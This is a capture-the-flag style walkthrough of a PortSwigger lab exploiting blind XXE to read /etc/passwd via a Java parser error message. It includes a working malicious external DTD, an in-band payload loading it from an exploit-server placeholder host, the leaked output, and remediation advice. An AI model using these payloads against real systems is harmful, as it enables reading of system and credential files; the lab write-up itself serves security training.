# Exploiting Blind XXE to Retrieve Data via Error Messages

- **Lab:** Exploiting blind XXE to retrieve data via error messages
- **Platform:** PortSwigger Web Security Academy
- **Category:** XML External Entity Injection (OWASP A05:2021, Security Misconfiguration; CWE-611), blind, data retrieval via a parser error message
- **Difficulty:** Practitioner
- **Tool:** Burp Suite Community (Repeater), PortSwigger exploit server
- **URL:** https://portswigger.net/web-security/xxe/blind/lab-xxe-with-data-retrieval-via-error-messages

## Environment & Scope

Isolated training lab on PortSwigger's Web Security Academy. Each lab runs on a dedicated, disposable instance tied to my own account, and the exploit server is the lab's own attacker-controlled host. No third-party or production systems were involved.

## Objective

The "Check stock" feature parses XML but does not return the result, so this is a blind XXE. Rather than exfiltrating out-of-band, the approach here is to trigger a parser error whose message contains the target file. A malicious external DTD reads `/etc/passwd`, then defines an entity that points at a nonexistent local file path with the file contents embedded in it; resolving that entity fails, and the parser's error message echoes the invalid path, which contains the file. The target is `/etc/passwd`, which is fine here because an error message can carry newline characters, unlike the URL used in out-of-band exfiltration. The goal is to read `/etc/passwd`.

## Reconnaissance

The stock check sends XML and does not reflect injected values, the same blind behaviour as the out-of-band exfiltration lab. The difference is the output channel: instead of the exploit server's access log, this technique routes the data into the application's own error response, which is useful when the parser returns verbose errors to the client.

## Exploitation

### Step 1: Host a malicious external DTD on the exploit server

I stored the following at `/exploit.dtd` on the exploit server:

```xml
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % eval "<!ENTITY &#x25; error SYSTEM 'file:///nonexistent/%file;'>">
%eval;
%error;
```

`%file` reads `/etc/passwd`. `%eval` declares a further parameter entity, `%error`, whose system identifier is a bogus local path, `file:///nonexistent/` followed by the contents of `%file`. Invoking `%error;` makes the parser try to open that nonexistent file; the open fails, and the resulting error message includes the path it attempted, which is `/nonexistent/` concatenated with `/etc/passwd`.

### Step 2: Invoke the external DTD from the in-band payload

In Repeater I set the stock check body to declare a parameter entity pointing at the hosted DTD and invoke it:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [<!ENTITY % xxe SYSTEM "https://YOUR-EXPLOIT-SERVER-ID.exploit-server.net/exploit.dtd"> %xxe;]>
<stockCheck><productId>1</productId><storeId>1</storeId></stockCheck>
```

### Step 3: Read the file from the error response

The response, a `400 Bad Request`, carried the file inside the error message:

```
"XML parser exited with error: java.io.FileNotFoundException: /nonexistent/root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
...
peter:x:12001:12001::/home/peter:/bin/bash
carlos:x:12002:12002::/home/carlos:/bin/bash
..."
```

The parser tried to open `/nonexistent/<contents of /etc/passwd>` and reported a `FileNotFoundException` with the full path, leaking `/etc/passwd` directly in the application's response. The lab registered as solved.

## Impact

Error-based retrieval brings the stolen data back in-band, through the application's own response, with no out-of-band connectivity required. That matters where egress is filtered and a URL-based exfiltration would never leave the network: a parser that resolves external entities and returns verbose errors still discloses files. The technique reads `/etc/passwd` here, but any file the parser can open, including configuration and secrets, would appear the same way. The enabler is the combination of external entity resolution and raw parser errors reaching the client.

## Remediation

- **Disable DTD processing and external entity resolution in the XML parser.** With external DTDs and parameter entities forbidden, the malicious DTD cannot be loaded or invoked. This is the root-cause fix.
- **Do not return raw parser errors to clients.** Catch parsing exceptions and return a generic error, logging the detail server-side, so a crafted error cannot become a data channel.
- **Prefer a format without entity features for simple inputs,** such as JSON, removing the DTD attack surface.

## Key takeaway

The endpoint was blind, but a crafted external DTD pointed `/etc/passwd` into a nonexistent file path, and the parser's `FileNotFoundException` echoed that path, leaking the file in the response. A verbose parser error is an in-band channel for blind XXE even when out-of-band interaction is blocked: disable external entity and DTD processing, and never return raw parser errors to the client.
